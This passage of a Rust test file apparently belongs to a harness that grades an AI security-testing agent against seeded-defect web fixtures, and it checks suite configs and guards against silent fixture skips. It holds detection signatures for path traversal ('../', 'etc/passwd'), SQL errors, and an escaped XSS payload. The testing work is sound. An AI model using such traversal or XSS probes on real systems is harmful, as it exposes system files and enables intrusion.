        for (name, path, _) in rows.iter() {
            let resp = c
                .get(format!("{u}{path}"))
                .send()
                .unwrap_or_else(|e| panic!("{mode}: GET {path}: {e}"));
            let status = resp.status().as_u16();
            let body = resp.bytes().unwrap().to_vec();
            got[ix].insert(name.to_string(), (status, body));
        }
        drop(fx);
    }
    let (d, cl) = (&got[0], &got[1]);

    // 1. status table + body sizes
    for &(name, _, _) in &rows {
        let want_status = if name == "missing" { 404 } else { 200 };
        for (ix, mode) in [(0, "defect"), (1, "clean")] {
            let (st, body) = &got[ix][name];
            assert_eq!(*st, want_status, "{mode}: GET {name}");
            if matches!(name, "missing" | "index" | "health" | "plain" | "long_q") {
                // a long but shapeless query is NOT a probe: only the five injected shapes get
                // the over-cap answer, so the fixture must not bloat everything
                assert!(
                    body.len() < CAP,
                    "{mode}: {name} must stay a small body ({})",
                    body.len()
                );
            } else {
                assert_eq!(
                    body.len(),
                    BODY,
                    "{mode}: {name} must answer the over-cap body"
                );
            }
        }
    }

    // 2. cross-mode byte identity -- only the traversal rows may differ, and the two traversal
    //    answers must be identical to each other WITHIN a mode (path-independence by design:
    //    the crawler may route a probe to "/" or "/search"; the answer must not depend on it)
    for &(name, _, may_differ) in &rows {
        let (_, bd) = &d[name];
        let (_, bc) = &cl[name];
        if may_differ {
            assert_ne!(bd, bc, "defect vs clean must differ on {name}");
            let first_diff = bd
                .iter()
                .zip(bc.iter())
                .position(|(x, y)| x != y)
                .unwrap_or_else(|| panic!("{name}: bodies equal after all"));
            assert!(
                first_diff >= CAP,
                "{name}: modes first differ at {first_diff}, inside the {CAP}-byte read cap -- \
                 the suites would then grade evidence the executor DID read and the \
                 Inconclusive would be a lie"
            );
        } else {
            assert_eq!(bd, bc, "{name}: modes must be byte-identical");
        }
    }
    let dt = &d["trav_search"].1;
    let ct = &cl["trav_search"].1;
    assert_eq!(dt, &d["trav_root"].1, "defect: / answer != /search answer");
    assert_eq!(ct, &cl["trav_root"].1, "clean: / answer != /search answer");

    // 3. the defect lives ONLY past the cap
    let at = dt
        .windows(MARKER.len())
        .position(|w| w == MARKER)
        .expect("defect traversal body must carry the /etc/passwd row somewhere");
    assert_eq!(
        at, MARKER_AT,
        "the row must sit at exactly {MARKER_AT} (cap + 465)"
    );
    assert_eq!(
        dt[MARKER_AT - 1],
        b'\n',
        "and be line-anchored for the judge's (?m) signature"
    );
    assert!(
        !dt[..CAP].windows(5).any(|w| w == b"root:"),
        "nothing resembling the row may sit inside the read cap"
    );
    for (ix, mode) in [(0usize, "defect"), (1, "clean")] {
        // The marker carries `root:` three times inside itself (`root:x:` and the two `/root:/`
        // fields), so defect mode counts 3 and clean 0 -- and every occurrence must sit past
        // the cap, since a readable one would grade a leak instead of forcing an Inconclusive.
        let want = if mode == "defect" { 3 } else { 0 };
        for name in ["trav_search", "trav_root"] {
            let hay = &got[ix][name].1;
            let offs: Vec<usize> = (0..hay.len().saturating_sub(4))
                .filter(|o| &hay[*o..*o + 5] == b"root:")
                .collect();
            assert_eq!(offs.len(), want, "{mode}: {name} `root:` offsets {offs:?}");
            for o in offs {
                assert!(
                    o >= CAP,
                    "{mode}: {name} exposes `root:` at {o}, inside the {CAP}-byte read cap"
                );
            }
        }
    }

    // 4. no signature inside the cap on any big body, in either mode; and the XSS echo stays
    //    escaped through the whole body, not just the readable prefix
    let sigs = [
        "Traceback (most recent call last)",
        "SQLSTATE",
        "error in your SQL syntax",
        "sqlite3.OperationalError",
        "unrecognized token",
        "../",
        "etc/passwd",
    ];
    for &(name, _, _) in &rows {
        if matches!(name, "missing" | "index" | "health" | "plain" | "long_q") {
            continue;
        }
        for (ix, mode) in [(0, "defect"), (1, "clean")] {
            let body = &got[ix][name].1;
            let head = String::from_utf8_lossy(&body[..body.len().min(CAP)]).to_lowercase();
            for sig in &sigs {
                assert!(
                    !head.contains(&sig.to_lowercase()),
                    "{mode}: {name} leaks signature {sig:?} INSIDE the readable cap"
                );
            }
        }
    }
    // The XSS rows: the wire query arrives fully percent-encoded (that is what builder.rs's
    // query_pairs_mut produces for a `<script>` payload), and the fixture html-escapes that raw
    // query into the page -- so the echo visible anywhere in the body is the PERCENT-encoded
    // text, and no raw `<` ever ships. "not reflected" read off a cap-cut prefix would then be
    // an over-claim: the reflection may well exist past byte 65,536. Both halves are pinned.
    for name in ["xss", "xss_root"] {
        for (ix, mode) in [(0, "defect"), (1, "clean")] {
            let body = String::from_utf8(got[ix][name].1.clone()).unwrap();
            assert!(
                !body.contains("<script"),
                "{mode}: {name} carries a RAW <script> -- the markup-sent gate would fire on \
                 evidence the target echoes unescaped, which this fixture must never do"
            );
            assert!(
                body.contains("alert(1)%3C%2Fscript%3E"),
                "{mode}: {name} lost the escaped echo of the payload the XSS case is built from"
            );
        }
    }
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn every_shipped_agent_suite_declares_a_case_floor() {
    // The default of 1 is a safety net, not a claim about the suite. Each agent suite is parseable
    // and floors its cases at 1 or more, so a probe class that silently stops emitting cases is
    // caught by the suite that owns it rather than by someone reading a green report.
    let opts = EvalOpts::default();
    let suites = load_suites(&crate_root(), &opts).unwrap();
    let mut agent = 0;
    for s in suites.iter().filter(|s| s.kind == SuiteKind::Agent) {
        agent += 1;
        assert!(
            s.thresholds.min_cases >= 1,
            "{} floors nothing; a suite that may legitimately run nothing has to say so with an \
             explicit 0 and a reason",
            s.name
        );
        // A suite with expectations is also guarded by recall: if a probe class dies, its expected
        // findings go missing and recall drops. Only the ones with nothing to expect are blind to
        // that, so those must state a floor above the default rather than inherit a 1 that a single
        // stray case would satisfy. Per-suite measurements are in the toml comments; each sits well
        // under half of what k=2 recorded this session.
        if s.expect.is_empty() {
            assert!(
                s.thresholds.min_cases >= 2,
                "{} has no [[expect]] and so no recall signal: it must state its own case floor \
                 (declared {})",
                s.name,
                s.thresholds.min_cases
            );
        }
    }
    assert!(
        agent >= 12,
        "expected most shipped suites to be agent suites, got {agent}"
    );
}

#[test]
fn forbid_verdict_fails_any_run_that_ends_with_it() {
    let s = agent_spec("forbid_verdict = [\"NO_GO\", \"error\"]");
    let ok = summarize_suite(
        &s,
        2,
        vec![
            run(1.0, 0, "GO", 1, 1.0),
            run(1.0, 0, "NOT_EVALUATED", 1, 1.0),
        ],
        None,
    );
    assert!(check(&ok, "forbidden verdict").ok);
    // case-insensitive, and one run is enough
    let bad = summarize_suite(
        &s,
        2,
        vec![run(1.0, 0, "GO", 1, 1.0), run(1.0, 0, "no_go", 1, 1.0)],
        None,
    );
    let c = check(&bad, "forbidden verdict");
    assert!(!c.ok && c.detail.contains("NO_GO or error"), "{}", c.detail);
    assert!(!bad.passed);
    // no runs: it never passes
    let none = summarize_suite(&s, 1, vec![], Some("run 1: boom".into()));
    assert!(!check(&none, "forbidden verdict").ok);
}

#[test]
fn expect_verdict_match_is_reported_and_exact() {
    let s = agent_spec("expect_verdict = \"NOT_EVALUATED\"");
    let ok = summarize_suite(&s, 1, vec![run(1.0, 0, "not_evaluated", 1, 1.0)], None);
    assert_eq!(ok.verdict_match, Some(true));
    let near = summarize_suite(&s, 1, vec![run(1.0, 0, "NOT_EVALUATED (x)", 1, 1.0)], None);
    assert_eq!(near.verdict_match, Some(false), "exact, not a prefix");
    assert!(!near.passed);
    let none = summarize_suite(&agent_spec("forbid_verdict = [\"X\"]"), 1, vec![], None);
    assert_eq!(
        none.verdict_match, None,
        "no expect_verdict: no match to report"
    );
}

#[test]
fn expect_blocker_must_be_in_the_ledger_of_every_run() {
    let s = agent_spec("expect_blocker = \"auth_wall\"");
    let with = |b: &[&str]| {
        let mut r = run(1.0, 0, "NOT_EVALUATED", 1, 1.0);
        r.blockers = b.iter().map(|x| x.to_string()).collect();
        r
    };
    let ok = summarize_suite(
        &s,
        2,
        vec![with(&["auth_wall"]), with(&["no_surface", "auth_wall"])],
        None,
    );
    assert!(check(&ok, "expected blocker").ok, "{:?}", ok.checks);
    assert_eq!(ok.blockers, ["auth_wall", "no_surface"]);
    let bad = summarize_suite(
        &s,
        2,
        vec![with(&["auth_wall"]), with(&["no_surface"])],
        None,
    );
    let c = check(&bad, "expected blocker");
    assert!(
        !c.ok && c.detail.contains("missing in run 1"),
        "{}",
        c.detail
    );
    // no blockers at all
    let none = summarize_suite(&s, 1, vec![with(&[])], None);
    assert!(!check(&none, "expected blocker").ok);
}

#[test]
fn agent_stats_reads_statuses_confidence_and_blocker_reasons_from_the_report() {
    use crate::agent::fixtures::{report, result};
    use crate::agent::{BlockReason, Blocker, EvidenceLedger};
    let mut rep = report("r");
    rep.executed_results = vec![
        result("TC-1", "authz", "PASS"),
        result("TC-2", "injection", "INCONCLUSIVE"),
        result("TC-3", "injection", "NOT_APPLICABLE"),
        result("TC-4", "state_transition", "BLOCKED"),
    ];
    let blocker = |reason| Blocker {
        reason,
        detail: String::new(),
        next_step: String::new(),
        case_ids: vec![],
    };
    rep.evidence_ledger = Some(EvidenceLedger {
        confidence: Some(40),
        blockers: vec![
            blocker(BlockReason::AuthWall),
            blocker(BlockReason::NoSurface),
            blocker(BlockReason::OutOfScope),
        ],
        ..Default::default()
    });
    let st = agent_stats(&rep);
    assert_eq!(
        st.cases,
        counts(&[
            ("PASS", 1),
            ("INCONCLUSIVE", 1),
            ("NOT_APPLICABLE", 1),
            ("BLOCKED", 1)
        ])
    );
    assert_eq!(st.confidence, Some(40));
    assert_eq!(st.blockers, ["auth_wall", "no_surface", "out_of_scope"]);
    // an old report without a ledger: statuses only
    rep.evidence_ledger = None;
    let st = agent_stats(&rep);
    assert_eq!((st.confidence, st.blockers.is_empty()), (None, true));
}

#[test]
fn suites_without_seeded_defects_need_a_verdict_or_blocker_expectation() {
    let bad = |t: &str| parse_suite(t, "x").is_err();
    let head = "name = \"t\"\nkind = \"agent\"\n";
    let tail = "\n[target]\nserver = \"s.py\"\n";
    assert!(bad(&format!("{head}{tail}")), "nothing to check");
    assert!(!bad(&format!("{head}forbid_verdict = [\"NO_GO\"]{tail}")));
    assert!(!bad(&format!(
        "{head}expect_verdict = \"NOT_EVALUATED\"{tail}"
    )));
    assert!(!bad(&format!("{head}expect_blocker = \"auth_wall\"{tail}")));
    // expect_blocker must name a real reason and belongs to the agent kind
    assert!(bad(&format!("{head}expect_blocker = \"login\"{tail}")));
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\nexpect_blocker = \"auth_wall\"\n[target]\npath = \"p\"\n"
    ));
    // a verdict cannot be both expected and forbidden
    assert!(bad(&format!(
        "{head}expect_verdict = \"GO\"\nforbid_verdict = [\"go\"]{tail}"
    )));
    // max_inconclusive_rate: agent kind, 0..=1
    assert!(!bad(&format!(
        "{head}forbid_verdict = [\"X\"]{tail}[thresholds]\nmax_inconclusive_rate = 0.25\n"
    )));
    assert!(bad(&format!(
        "{head}forbid_verdict = [\"X\"]{tail}[thresholds]\nmax_inconclusive_rate = 1.5\n"
    )));
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\nforbid_verdict = [\"X\"]\n[target]\npath = \"p\"\n[thresholds]\nmax_inconclusive_rate = 0.2\n"
    ));
    // server_args need a server
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\nforbid_verdict = [\"X\"]\n[target]\npath = \"p\"\nserver_args = [\"--clean\"]\n"
    ));
}

#[test]
fn markdown_shows_the_new_metrics_and_the_blockers() {
    let mut s = agent_spec("expect_blocker = \"auth_wall\"");
    s.thresholds.max_inconclusive_rate = Some(0.5);
    let mut r = run(1.0, 0, "NOT_EVALUATED", 5, 1.0);
    r.precision = 1.0;
    r.blockers = vec!["auth_wall".into()];
    let r = r.with_stats(RunStats::from_statuses(
        ["PASS", "INCONCLUSIVE", "BLOCKED"],
        Some(50),
        vec!["auth_wall".into()],
    ));
    let res = summarize_suite(&s, 1, vec![r], None);
    assert_eq!(res.confidence, Some(50));
    let md = render_markdown(&EvalSummary {
        version: "0".into(),
        started: "now".into(),
        k: 1,
        passed: res.passed,
        suites: vec![res],
        report_json: PathBuf::new(),
        report_md: PathBuf::new(),
    });
    assert!(
        md.contains("| precision | FP | inconclusive | confidence |"),
        "{md}"
    );
    assert!(md.contains("| 1.00 | 0 | 50% | 50% |"), "{md}");
    assert!(md.contains("- blockers reported: auth_wall"), "{md}");
    assert!(
        md.contains("- run 1 cases: BLOCKED 1, INCONCLUSIVE 1, PASS 1"),
        "{md}"
    );
    assert!(md.contains("PASS expected blocker"), "{md}");
    assert!(
        md.contains("PASS inconclusive rate: worst run 50% vs <= 50%"),
        "{md}"
    );
}

#[test]
fn the_spa_suites_are_wired_to_the_fixture() {
    let load = |name: &str| {
        let text =
            std::fs::read_to_string(crate_root().join(format!("tests/eval/{name}.toml"))).unwrap();
        parse_suite(&text, name).unwrap()
    };
    let spa = load("agent-spa");
    assert!(
        spa.target.spec.is_none(),
        "the agent has to find the API itself"
    );
    assert_eq!(spa.expect_verdict.as_deref(), Some("NO_GO"));
    assert_eq!(spa.thresholds.max_inconclusive_rate, Some(0.25));
    assert!(spa.thresholds.min_recall >= 0.85);
    assert_eq!(spa.expect.len(), 3, "one expectation per seeded bug");
    assert!(spa.target.server_args.is_empty());
    let clean = load("agent-spa-clean");
    assert_eq!(clean.target.server_args, ["--clean"]);
    assert_eq!(clean.forbid_verdict, ["NO_GO"]);
    assert!(clean.expect.is_empty() && clean.thresholds.max_false_positives <= 1);
    assert_eq!(clean.thresholds.max_inconclusive_rate, Some(0.25));
    assert_eq!(
        clean.target.tokens, spa.target.tokens,
        "same accounts, no bugs"
    );
    let noauth = load("agent-spa-noauth");
    assert!(
        noauth.target.tokens.is_empty(),
        "no credentials is the point"
    );
    assert_eq!(noauth.expect_verdict.as_deref(), Some("NOT_EVALUATED"));
    assert_eq!(noauth.expect_blocker.as_deref(), Some("auth_wall"));
    for s in [&spa, &clean, &noauth] {
        assert_eq!(
            s.target.server.as_deref(),
            Some("tests/fixtures/spa-next/server.py")
        );
    }
}

/// `race` and `race-clean` are one measurement seen from both sides, so the two
/// files must agree on everything except which handler answers. If they drift -
/// different spec, different profile, an expectation added to the clean side - the
/// suites stop being a pair and start being two unrelated tests that happen to share
/// a fixture. The wiring is asserted here; the fixture's behaviour is asserted by
/// `the_race_fixture_underflows_only_under_concurrency`.
#[test]
fn the_race_suites_are_the_same_run_with_the_fix_toggled() {
    let load = |name: &str| {
        let text =
            std::fs::read_to_string(crate_root().join(format!("tests/eval/{name}.toml"))).unwrap();
        parse_suite(&text, name).unwrap()
    };
    let race = load("race");
    assert_eq!(race.expect_verdict.as_deref(), Some("CONDITIONAL_GO"));
    assert!(race.thresholds.min_recall >= 1.0);
    assert_eq!(race.expect.len(), 1, "one seeded defect");
    assert_eq!(race.expect[0].rule, "race_condition");
    assert!(race.target.server_args.is_empty());
    let clean = load("race-clean");
    assert_eq!(clean.target.server_args, ["--clean"]);
    assert_eq!(
        clean.forbid_verdict,
        ["NO_GO"],
        "nothing to find, so nothing may carry a release gate"
    );
    assert!(
        clean.expect.is_empty() && clean.thresholds.max_false_positives == 0,
        "the clean side is graded on silence"
    );
    assert_eq!(clean.thresholds.max_inconclusive_rate, Some(0.25));
    for s in [&race, &clean] {
        assert_eq!(
            s.target.server.as_deref(),
            Some("tests/fixtures/race/server.py")
        );
        assert_eq!(
            s.target.spec.as_deref(),
            Some("tests/fixtures/race/openapi.json")
        );
        assert!(s.target.tokens.is_empty(), "atomicity needs no identity");
        assert_eq!(s.target.profile, "standard");
    }
}

fn crate_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

/// Whether the interpreter the harness would use is genuinely absent.
fn python_available() -> bool {
    let interpreter = std::env::var("READYHAI_EVAL_PYTHON").unwrap_or_else(|_| "python3".into());
    Command::new(&interpreter)
        .args(["-c", ""])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .is_ok()
}

/// Start a fixture, or `None` when this machine has no Python at all.
///
/// The distinction is the whole point of this helper. Every fixture-backed test here used to
/// translate *any* `Fixture::start` error into "skipping: no usable python3", which cannot tell an
/// absent interpreter from a fixture that raised on its first line — so a broken fixture made the
/// test built on top of it report `ok`. That is how `xxe_fixture_grants...` passed against a
/// fixture it had just killed, and it is the silent green this file exists to prevent. An absent
/// interpreter is a real environmental fact and may skip; a fixture that will not boot is a bug in
/// the repo and must fail.
fn start_fixture(script: &Path, log: &Path, args: &[String]) -> Option<Fixture> {
    match Fixture::start(script, log, args) {
        Ok(f) => Some(f),
        Err(e) if !python_available() => {
            eprintln!("skipping: no usable python3 ({e:#})");
            None
        }
        Err(e) => panic!(
            "fixture {} (log {}) would not start ({e:#}); a fixture that dies at start is a \
             broken test, not a machine without Python -- only a missing interpreter may skip",
            script.display(),
            log.display()
        ),
    }
}

// ---------------------------------------------------------------------------------------------
// The silent-skip guard.
//
// Everything above `start_fixture` is a contract in prose: *only an absent interpreter may skip;
// a fixture that dies at startup must panic*. Prose is exactly what a well-meant "let me simplify
// this helper" edit deletes, and the symptom of that deletion is a green suite that measured
// nothing -- the bug this file already caught once (`xxe_fixture_grants...` passing against a
// fixture it had just killed). So the test below reads the text of this very file
// (`include_str!("tests.rs")` -- the same idiom `src/agent/exploit/coverage.rs` uses on
// `../react.rs`, no new dependency) and holds it to four mechanical invariants:
//
//   (4) `start_fixture` keeps its contract comment, its gated skip arm
//       `Err(e) if !python_available() =>`, and its `Err(e) => panic!(` arm, and gains no
//       ungated `=> None` arm;
//   (1) every `Fixture::start(` call site outside the helper's own body terminates on failure:
//       its statement must contain `.unwrap()`, `.expect(`, `panic!`, or an
//       `unwrap_or_else(|e| panic!(..))`;
//   (3) every `let Some(fx) = start_fixture(..) else { .. }` arm ends the test (`return;`,
//       `return ( .. );`, `break;`, `panic!`) or carries the comment that says skipping is
//       allowed because there is no python3 on the machine;
//   (2) every `defect.iter()`/`clean.iter()` `zip` is preceded, in the same column-0 `fn`, by
//       `assert_eq!(defect.len(), clean.len(), ..)`. `zip` truncates to the shorter side, so a
//       fixture that grows a row in one mode only turns every zipped row after the growth into
//       a comparison of the wrong pair -- the drift-pair analogue of the silent skip.
//
// What the scanner is, honestly: comments (`//` and `/* */`), `".."` strings and char literals
// are blanked to spaces before any pattern is searched, so no comment can satisfy a rule and
// none can trip one -- that is how this very banner can write `Fixture::start(` and
// `.unwrap_or(None)` without becoming a call site. Offsets found in the blanked copy index the
// real file directly, so failure messages name true line numbers. Deliberate limits: raw
// strings are treated as ordinary code (none in this file contains a searched pattern, and the
// per-section counts below go red if a pattern ever disappears rather than hides); a `'` is a
// char literal only when it closes within its line; the statement scan follows `;` and matched
// braces, not the whole grammar.

/// `text` with every comment, string and char literal blanked to spaces (newlines kept), the
/// same byte length as `text` so offsets are interchangeable between the two.
fn guard_blank_noncode(text: &str) -> String {
    fn blank(out: &mut [u8], s: usize, e: usize) {
        for slot in &mut out[s..e] {
            if *slot != b'\n' {
                *slot = b' ';
            }
        }
    }
    let b = text.as_bytes();
    let mut out = b.to_vec();
    let mut i = 0usize;
    while i < b.len() {
        let c = b[i];
        if c == b'/' && b.get(i + 1) == Some(&b'/') {
            let e = text[i..].find('\n').map(|k| i + k).unwrap_or(b.len());
            blank(&mut out, i, e);
            i = e;
        } else if c == b'/' && b.get(i + 1) == Some(&b'*') {
            let (mut j, mut depth) = (i + 2usize, 1i32);
            while j + 1 < b.len() && depth > 0 {
                if b[j] == b'*' && b[j + 1] == b'/' {
                    depth -= 1;
                    j += 2;
                } else if b[j] == b'/' && b[j + 1] == b'*' {
                    depth += 1;
                    j += 2;
                } else {
                    j += 1;
                }
            }
            let e = if depth == 0 { j } else { b.len() };
            blank(&mut out, i, e);
            i = e;
        } else if c == b'"' {
            let mut j = i + 1;
            while j < b.len() && b[j] != b'"' {
                j += 1 + usize::from(b[j] == b'\\');
            }
            let e = (j + 1).min(b.len());
            blank(&mut out, i, e);
            i = e;
        } else if c == b'\'' {
            // Char literal vs lifetime: a char literal closes with a second `'` within a few
            // bytes of its opening one (`'x'`, `'\n'`); a lifetime (`'a`, `'de`) does not.
            let esc = b.get(i + 1) == Some(&b'\\');
            let close = if esc {
                text[i + 2..].find('\'').map(|k| i + 2 + k)
            } else {
                text[i + 1..].find('\'').map(|k| i + 1 + k)
            };
            match close {
                Some(e) if e - i <= 4 && text[i + 1..e].find('\n').is_none() => {
                    blank(&mut out, i, e + 1);
                    i = e + 1;
                }
                _ => i += 1,
            }
        } else {
            i += 1;
        }
    }
    String::from_utf8(out).expect("blanking only writes ASCII spaces over a valid String")
}

/// All byte offsets of `needle` in `hay`.
fn guard_indices(hay: &str, needle: &str) -> Vec<usize> {
    let mut hits = Vec::new();
    let mut p = 0usize;
    while let Some(k) = hay[p..].find(needle) {
        hits.push(p + k);
        p += k + 1;
    }
    hits
}

/// Index of the `)` matching the `(` at `open`.
fn guard_pair(code: &str, open: usize) -> Option<usize> {
    let mut depth = 0i64;
    let mut i = open;
    while i < code.len() {
        match code.as_bytes()[i] {
            b'(' => depth += 1,
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

/// Index of the `}` matching the `{` at `open`.
fn guard_pair_brace(code: &str, open: usize) -> Option<usize> {
    let mut depth = 0i64;
    let mut i = open;
    while i < code.len() {
        match code.as_bytes()[i] {
            b'{' => depth += 1,
            b'}' => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

/// 1-based line number of a byte offset.
fn guard_line(text: &str, at: usize) -> usize {
    text[..at].matches('\n').count() + 1
}

/// Byte offset of the first character of the line containing `at`.
fn guard_line_start(text: &str, at: usize) -> usize {
    text[..at].rfind('\n').map(|k| k + 1).unwrap_or(0)
}

/// Offset of every line that begins a column-0 `fn` statement -- the split the invariant is
/// worded by (`\nfn `, `\npub fn `, `\npub(crate) fn `, `\nasync fn `). A `fn` indented inside
/// another body is NOT a boundary, which is what lets a nested `fn probe(..)` sit between a
/// length pin and the `zip` that pin bounds without hiding the pin.
fn guard_top_fn_starts(blank: &str) -> Vec<usize> {
    let mut out = Vec::new();
    let mut off = 0usize;
    for line in blank.split_inclusive('\n') {
        if ["fn ", "pub fn ", "pub(crate) fn ", "async fn "]
            .iter()
            .any(|kw| line.starts_with(kw))
        {
            out.push(off);
        }
        off += line.len();
    }
    out
}

/// `[start, end)`: the line start of the column-0 `fn` owning `at`, and that of the next one.
fn guard_region(starts: &[usize], at: usize, len: usize) -> (usize, usize) {
    // `starts` is ascending (the scan walks the file forward), so the first hit when reading it
    // backwards is the largest start at or before `at`.
    let fs = starts.iter().copied().rev().find(|&s| s <= at).unwrap_or(0);
    let fe = starts.iter().find(|&&s| s > at).copied().unwrap_or(len);
    (fs, fe)
}

/// Name of the `fn` whose statement starts at `fs` (for panic prose).
fn guard_fn_name(text: &str, fs: usize) -> String {
    let line = text[fs..].lines().next().unwrap_or_default();
    let after_kw = match line.find("fn ") {
        Some(k) => &line[k + 3..],
        None => line,
    };
    after_kw
        .trim()
        .split('(')
        .next()
        .unwrap_or_default()
        .trim()
        .to_owned()
}

/// The span of `code` to scrutinise for a terminator around the call at `off`: from `off`
/// through the `;` that ends the statement, or, when a `match` arm block or a final block
/// follows the call's own closing paren, through that block. Whitespace then `.` continues the
/// scan (a chain split across lines); any other token after a newline ends it.
fn guard_call_site_scope(code: &str, off: usize) -> (usize, usize) {
    let open = off + "Fixture::start".len();
    let Some(close) = guard_pair(code, open) else {
        return (off, code.len());
    };
    let mut j = close + 1;
    let end = loop {
        match code.as_bytes().get(j) {
            None => break code.len(),
            Some(b';') => break j + 1,
            Some(b'{') => {
                break guard_pair_brace(code, j)
                    .map(|b| b + 1)
                    .unwrap_or(code.len());
            }
            Some(b'\n') => {
                if code[j + 1..].trim_start().starts_with('.') {
                    j += 1; // a method chain continued on the next line is still this statement
                } else {
                    break j;
                }
            }
            _ => j += 1,
        }
    };
    (off, end)
}

/// Top-level comma split of a call's argument text (the pin's message may contain commas).
fn guard_split_args(inner: &str) -> Vec<&str> {
    let mut depth = 0i64;
    let mut args = Vec::new();
    let mut start = 0usize;
    for (i, c) in inner.char_indices() {
        match c {
            '(' | '[' | '{' => depth += 1,
            ')' | ']' | '}' => depth -= 1,
            ',' if depth == 0 => {
                args.push(inner[start..i].trim());
                start = i + 1;
            }
            _ => {}
        }
    }
    let last = inner[start..].trim();
    if !last.is_empty() {
        args.push(last);
    }
    args
}

/// A snippet squashed onto nothing but single spaces, for panic prose.
fn guard_oneline(s: &str, max: usize) -> String {
    let flat = s.split_whitespace().collect::<Vec<_>>().join(" ");
    let cut: String = flat.chars().take(max).collect();
    if cut.len() < flat.len() {
        format!("{cut}..")
    } else {
        cut
    }
}

#[test]
fn a_silent_fixture_skip_would_fail_this_test() {
    // A file may include itself: no new dependency, no build.rs, no side-car fixture file.
    const SELF: &str = include_str!("tests.rs");
    let code = guard_blank_noncode(SELF);
    let len = code.len();
    let starts = guard_top_fn_starts(&code);

    //---- (4) the helper keeps its contract: comment, gated skip arm, panic arm ---------------
    let helper_at = guard_indices(&code, "fn start_fixture(")
        .first()
        .copied()
        .unwrap_or_else(|| {
            panic!(
                "`start_fixture` is gone from this file. It is the only place entitled to turn a \
                 fixture-start error into a skip; without it every fixture-backed test here \
                 re-decides for itself whether a fixture that never booted may report ok."
            )
        });
    let (hs, he) = guard_region(&starts, helper_at, len);
    let helper = code[hs..he].to_owned();
    let helper_line = guard_line(SELF, hs);
    // The doc comment directly above the helper must still state the contract. Checked on the
    // helper's own comment, not just "somewhere in the file", or this test's prose would satisfy
    // it forever.
    let doc: String = SELF[..hs]
        .lines()
        .rev()
        .take_while(|l| l.trim_start().starts_with("///"))
        .collect::<Vec<_>>()
        .into_iter()
        .rev()
        .collect::<Vec<_>>()
        .join("\n");
    for phrase in ["may skip", "must fail"] {
        if !doc.contains(phrase) {
            panic!(
                "line {helper_line}: the doc comment above `start_fixture` no longer contains \
                 '{phrase}'. The skip it performs is defensible precisely because the comment \
                 says why -- keep the contract visible, not just the code."
            );
        }
    }
    if !helper.contains("Err(e) if !python_available() =>") {
        panic!(
            "line {helper_line}: `start_fixture` lost its `Err(e) if !python_available() =>` arm, \
             so a fixture that dies at startup can now be reported as 'this machine has no \
             python3'. That is the silent green this file exists to prevent: restore the gated \
             arm, or make every caller terminate on any error."
        );
    }
    if !helper.contains("Err(e) => panic!(") {
        panic!(
            "line {helper_line}: `start_fixture` lost its `Err(e) => panic!(..)` arm, so a \
             fixture that will not boot no longer fails the suite. A dead fixture is a bug in the \
             repo, not a fact about the machine it ran on."
        );
    }
    for off in guard_indices(&helper, "=> None") {
        let back = helper[..off].rfind('{').unwrap_or(0);
        let pattern = helper[back..off].trim().to_owned();
        if !pattern.contains("python_available") {
            panic!(
                "line {helper_line}: `start_fixture` has an ungated `=> None` arm (pattern \
                 after the opening brace: `{}`). Only the `!python_available()` case may yield \
                 None; any other None turns a broken fixture into a silent skip.",
                guard_oneline(&pattern, 120)
            );
        }
    }

    //---- (1) every other direct Fixture::start(..) terminates on failure ---------------------
    let mut checked_starts = 0usize;
    for off in guard_indices(&code, "Fixture::start(") {
        let (fs, fe) = guard_region(&starts, off, len);
        if code[fs..fe].contains("fn start_fixture(") {
            continue; // inside the helper itself: section (4) is the check on that body
        }
        let (ss, se) = guard_call_site_scope(&code, off);
        let stmt = code[ss..se].to_owned();
        let terminates = stmt.contains(".unwrap()")
            || stmt.contains(".expect(")
            || stmt.contains("panic!")
            // `unwrap_or_else(|e| panic!(..))` terminates; a bare `unwrap_or_else` is a bypass.
            || (stmt.contains("unwrap_or_else(") && stmt.contains("panic!"));
        let line = guard_line(SELF, off);
        if !terminates {
            panic!(
                "line {line}: the `Fixture::start(..)` call in `{}` does not terminate on a \
                 failure (`{}`). Only `start_fixture` may translate a start error into a skip, \
                 and only for a genuinely absent interpreter -- an `.unwrap_or(None)`, `.ok()?`, \
                 `let _ =` or `_ => return` shape here turns a broken fixture into a green test \
                 that measured nothing.",
                guard_fn_name(&code, fs),
                guard_oneline(&stmt, 160)
            );
        }
        checked_starts += 1;
    }
    assert!(
        checked_starts >= 1,
        "this guard checked {checked_starts} direct `Fixture::start(..)` call sites, but the \
         file ships one outright (the hygiene read of the race fixture). If that call moved, move \
         the guard with it in the same commit -- it must not go green because it found nothing."
    );

    //---- (3) every start_fixture skip arm ends the test or cites the allowance ----------------
    let mut checked_skips = 0usize;
    for off in guard_indices(&code, "let Some(fx) = start_fixture(") {
        let line = guard_line(SELF, off);
        let (fs, _) = guard_region(&starts, off, len);
        let owner = guard_fn_name(&code, fs);
        let Some(ek) = code[off..].find("else").map(|k| off + k) else {
            panic!(
                "line {line}: `let Some(fx) = start_fixture(..)` in `{owner}` no longer uses the \
                 `else {{ .. }}` shape this guard reads. Change the guard in the same edit that \
                 changes the call shape; do not lose the check on the way."
            );
        };
        let mut j = ek + "else".len();
        while matches!(
            code.as_bytes().get(j),
            Some(b' ') | Some(b'\t') | Some(b'\n') | Some(b'\r')
        ) {
            j += 1;
        }
        if code.as_bytes().get(j) != Some(&b'{') {
            panic!(
                "line {line}: the `else` of a `let Some(fx) = start_fixture(..) else ..` in \
                 `{owner}` is not followed by a block this guard can read. Update the guard in \
                 the same commit that changes the shape; do not simply make the skip unpoliced."
            );
        }
        let be = guard_pair_brace(&code, j).unwrap_or(len - 1);
        let body = SELF[j..=be].to_owned(); // raw text: licensing comments live inside it
        let terminates = ["return;", "return (", "break;", "panic!"]
            .iter()
            .any(|p| body.contains(p));
        if !terminates {
            let previous = &SELF[guard_line_start(SELF, off)..j];
            let licensed = ["skipping is allowed", "no python3 on this machine"]
                .iter()
                .any(|p| body.contains(p) || previous.contains(p));
            if !licensed {
